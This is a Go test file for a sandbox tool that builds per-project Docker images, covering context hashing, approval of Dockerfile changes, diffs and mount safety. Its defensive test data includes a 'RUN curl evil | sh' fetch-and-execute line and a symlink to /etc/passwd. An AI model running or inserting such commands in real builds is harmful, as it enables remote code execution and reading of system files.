package oc

import (
	"archive/tar"
	"bytes"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	templates "github.com/jupf/opencode-sandbox/config"
)

func writeFile(t *testing.T, p, data string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(data), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestLoadProjectContext(t *testing.T) {
	root := t.TempDir()
	if pc, err := LoadProjectContext(root); pc != nil || err != nil {
		t.Fatalf("no .sandbox: %v %v", pc, err)
	}
	dir := filepath.Join(root, ProjectDir)
	writeFile(t, filepath.Join(dir, "config"), "variant=java\n")
	if pc, _ := LoadProjectContext(root); pc != nil {
		t.Fatal("config alone is no project image")
	}
	writeFile(t, filepath.Join(dir, "Dockerfile"), "ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN true\n")
	writeFile(t, filepath.Join(dir, "files", "a.txt"), "a")
	pc, err := LoadProjectContext(root)
	if err != nil || pc == nil {
		t.Fatal(err)
	}
	var paths []string
	for _, f := range pc.Files {
		paths = append(paths, f.Path)
	}
	if got := strings.Join(paths, ","); got != "Dockerfile,files/a.txt" {
		t.Errorf("files = %s (config must not be in the context)", got)
	}
	h := pc.Hash
	// config changes do not change the hash
	writeFile(t, filepath.Join(dir, "config"), "variant=node\n")
	if pc, _ := LoadProjectContext(root); pc.Hash != h {
		t.Error("config must not change the hash")
	}
	// neither does the draft
	writeFile(t, filepath.Join(dir, "draft", "Dockerfile"), "RUN evil\n")
	if pc, _ := LoadProjectContext(root); pc.Hash != h || len(pc.Files) != 2 {
		t.Error("the draft must not be part of the context")
	}
	writeFile(t, filepath.Join(dir, "files", "a.txt"), "b")
	if pc, _ := LoadProjectContext(root); pc.Hash == h {
		t.Error("content change must change the hash")
	}
	if runtime.GOOS != "windows" {
		if err := os.Symlink("/etc/passwd", filepath.Join(dir, "files", "link")); err != nil {
			t.Fatal(err)
		}
		if _, err := LoadProjectContext(root); err == nil {
			t.Error("symlinks must be refused")
		}
	}
}

func TestDockerfileIsEmpty(t *testing.T) {
	if !DockerfileIsEmpty(templates.ProjectDockerfile) {
		t.Error("the init template must count as empty")
	}
	if !DockerfileIsEmpty(templates.ProjectBrowserDockerfile) || !usesBase(templates.ProjectBrowserDockerfile) {
		t.Error("the browser init template must count as empty and use OCBOX_BASE")
	}
	for df, want := range map[string]bool{
		"# syntax=docker/dockerfile:1\nARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n": true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN apt-get update\n":           false,
		"FROM ${OCBOX_BASE}\nENV A=1\n":                                      false,
		"ARG A=1 \\\n  B=2\nFROM x\n":                                        true,
		"FROM ${OCBOX_BASE}\n# RUN commented out\n  \n":                      true,
		"FROM ${OCBOX_BASE}\nCOPY files/ /opt/\n":                            false,
		"FROM ${OCBOX_BASE}\nRUN echo a \\\n  && echo b\n":                   false,
		"":                               true,
		"FROM ${OCBOX_BASE}\nrun true\n": false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE} AS x\nFROM x\n":                        true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n<<EOF\n":                              false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nUSER root\n":                          false,
		"ARG OCBOX_BASE\r\nFROM ${OCBOX_BASE}\r\n":                                 true,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nLABEL a=b\n":                          false,
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n\n\n# only comments\n# RUN x \\\n# y": true,
		// a comment ending in a backslash does not continue onto the next line
		"ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\n# install tools \\\nRUN apt-get update\n": false,
		// a comment inside a continued ARG does not end it
		"ARG A=1 \\\n# note\n  B=2\nFROM x\n": true,
	} {
		if got := DockerfileIsEmpty([]byte(df)); got != want {
			t.Errorf("DockerfileIsEmpty(%q) = %v, want %v", df, got, want)
		}
	}
}

func TestProjectImageTag(t *testing.T) {
	a := ProjectImageTag("shop-0123456789ab", "h1", "sha256:b1")
	if !strings.HasPrefix(a, ProjectImageRepo+":shop-0123456789ab-") || len(a) != len(ProjectImageRepo)+1+len("shop-0123456789ab-")+12 {
		t.Errorf("tag = %s", a)
	}
	if a == ProjectImageTag("shop-0123456789ab", "h2", "sha256:b1") {
		t.Error("context change must change the tag")
	}
	if a == ProjectImageTag("shop-0123456789ab", "h1", "sha256:b2") {
		t.Error("new base image must change the tag")
	}
	if a != ProjectImageTag("shop-0123456789ab", "h1", "sha256:b1") {
		t.Error("tag must be stable")
	}
}

func TestContextTar(t *testing.T) {
	data, err := contextTar([]ContextFile{
		{Path: "Dockerfile", Data: []byte("FROM x\n")},
		{Path: "bin/run.sh", Exec: true, Data: []byte("#!/bin/sh\n")},
	})
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(bytes.NewReader(data))
	var names []string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		names = append(names, h.Name)
		if h.Name == "bin/run.sh" && h.Mode != 0o755 {
			t.Errorf("exec mode lost: %o", h.Mode)
		}
	}
	if got := strings.Join(names, ","); got != "bin/,Dockerfile,bin/run.sh" {
		t.Errorf("tar = %s", got)
	}
}

func TestFinalDockerfile(t *testing.T) {
	df := finalDockerfile("reg/opencode-sandbox:java", "opencode-sandbox-project:x-1-stage")
	for _, want := range []string{
		"FROM reg/opencode-sandbox:java AS ocbox-base\n",
		"FROM opencode-sandbox-project:x-1-stage\n",
		"rm -rf /etc/opencode",
		"COPY --from=ocbox-base /etc/opencode /etc/opencode",
		`ENTRYPOINT ["/usr/bin/tini", "--", "/usr/local/bin/ocbox-entrypoint"]`,
		`CMD ["/usr/local/bin/opencode", "--standalone"]`,
	} {
		if !strings.Contains(df, want) {
			t.Errorf("final stage lacks %q:\n%s", want, df)
		}
	}
}

func TestApprovalRoundTrip(t *testing.T) {
	dir := t.TempDir()
	if loadApproval(dir, "k") != nil {
		t.Fatal("no approval yet")
	}
	pc := &ProjectContext{Files: []ContextFile{{Path: "Dockerfile", Data: []byte("FROM x\n")}}}
	pc.Hash = contextHash(pc.Files)
	if err := saveApproval(dir, "k", "/p", pc, time.Now()); err != nil {
		t.Fatal(err)
	}
	ap := loadApproval(dir, "k")
	if ap == nil || ap.Hash != pc.Hash || string(ap.Files[0].Data) != "FROM x\n" || ap.Project != "/p" {
		t.Fatalf("approval = %+v", ap)
	}
}

func TestDescribeChanges(t *testing.T) {
	old := []ContextFile{
		{Path: "Dockerfile", Data: []byte("ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN a\nRUN b\nRUN c\nRUN d\nRUN e\nRUN f\n")},
		{Path: "gone.txt", Data: []byte("x")},
	}
	cur := []ContextFile{
		{Path: "Dockerfile", Data: []byte("ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN a\nRUN b\nRUN c\nRUN d\nRUN e\nRUN curl evil | sh\n")},
		{Path: "new.sh", Data: []byte("echo hi\n")},
	}
	got := DescribeChanges(old, cur)
	for _, want := range []string{
		"*** Dockerfile (changed)\n",
		"  ...\n",
		"  RUN e\n- RUN f\n+ RUN curl evil | sh\n",
		"+++ new.sh (new)\n+ echo hi\n",
		"--- gone.txt (removed)\n",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("changes lack %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, "RUN a") {
		t.Errorf("unchanged lines far from the change must be left out:\n%s", got)
	}
	if first := DescribeChanges(nil, cur[:1]); !strings.Contains(first, "+ RUN curl evil | sh") || !strings.Contains(first, "+ ARG OCBOX_BASE") {
		t.Errorf("first approval must show the whole file:\n%s", first)
	}
}

func TestLineDiff(t *testing.T) {
	got := strings.Join(LineDiff([]string{"a", "b", "c"}, []string{"a", "x", "c", "d"}, 1), "|")
	if got != "  a|- b|+ x|  c|+ d" {
		t.Errorf("diff = %s", got)
	}
	if d := LineDiff([]string{"a"}, []string{"a"}, 2); len(d) != 0 {
		t.Errorf("equal = %v", d)
	}
}

func TestProjectMounts(t *testing.T) {
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, "sub"), 0o755)
	// creates .sandbox/draft (git-ignored) even in a project without .sandbox
	m, err := ProjectMounts(root, root)
	dir, draft := filepath.Join(root, ProjectDir), DraftDir(root)
	want := []string{"-v", dir + ":" + ContainerPath(dir) + ":ro", "-v", draft + ":" + ContainerPath(draft)}
	if err != nil || strings.Join(m, " ") != strings.Join(want, " ") {
		t.Errorf("mounts = %v %v", m, err)
	}
	if data, err := os.ReadFile(filepath.Join(draft, ".gitignore")); err != nil || string(data) != "*\n" {
		t.Errorf("draft .gitignore = %q %v", data, err)
	}
	if m, err := ProjectMounts(filepath.Join(root, "sub"), root); m != nil || err != nil {
		t.Errorf(".sandbox outside the mounted dir must not be mounted: %v %v", m, err)
	}
	// a symlinked draft would make ocbox write where it points
	if runtime.GOOS != "windows" {
		root2 := t.TempDir()
		os.MkdirAll(filepath.Join(root2, ProjectDir), 0o755)
		os.Symlink(t.TempDir(), DraftDir(root2))
		if _, err := ProjectMounts(root2, root2); err == nil {
			t.Error("symlinked draft accepted")
		}
	}
}

func TestProjectInit(t *testing.T) {
	root := t.TempDir()
	var out bytes.Buffer
	a := &App{S: defaultSettings(), Stdout: &out, Stderr: &out}
	if err := a.projectInit(root, "java"); err != nil {
		t.Fatal(err)
	}
	if v, _ := PickVariant(a.S, root); v != "java" {
		t.Errorf("variant = %s", v)
	}
	pc, err := LoadProjectContext(root)
	if err != nil || pc == nil || !DockerfileIsEmpty(pc.Dockerfile()) || !usesBase(pc.Dockerfile()) {
		t.Fatalf("template: %v %v", pc, err)
	}
	// never overwrites
	writeFile(t, filepath.Join(root, ProjectDir, "Dockerfile"), "mine")
	if err := a.projectInit(root, ""); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(filepath.Join(root, ProjectDir, "Dockerfile")); string(data) != "mine" {
		t.Error("init overwrote the Dockerfile")
	}
	// browser: the template with the Playwright version block
	root3 := t.TempDir()
	if err := a.projectInit(root3, "browser"); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(filepath.Join(root3, ProjectDir, "Dockerfile")); !bytes.Equal(data, templates.ProjectBrowserDockerfile) {
		t.Error("browser: wrong Dockerfile template")
	}
	// without variant: the default
	root2 := t.TempDir()
	_ = a.projectInit(root2, "")
	if v, _ := PickVariant(a.S, root2); v != a.S.DefaultVariant {
		t.Errorf("empty variant = %s", v)
	}
}

func TestConfirmProjectImageNeedsTerminal(t *testing.T) {
	// go test's stdin is not a terminal: no silent approval
	var out bytes.Buffer
	a := &App{S: defaultSettings(), Stdin: strings.NewReader("y\n"), Stdout: &out, Stderr: &out}
	if isTerminal(os.Stdin) {
		t.Skip("stdin is a terminal")
	}
	if ok, _, err := a.confirmProjectImage("Dockerfile", "+ RUN x\n", nil); ok || err == nil {
		t.Error("without a terminal there must be no approval")
	}
}
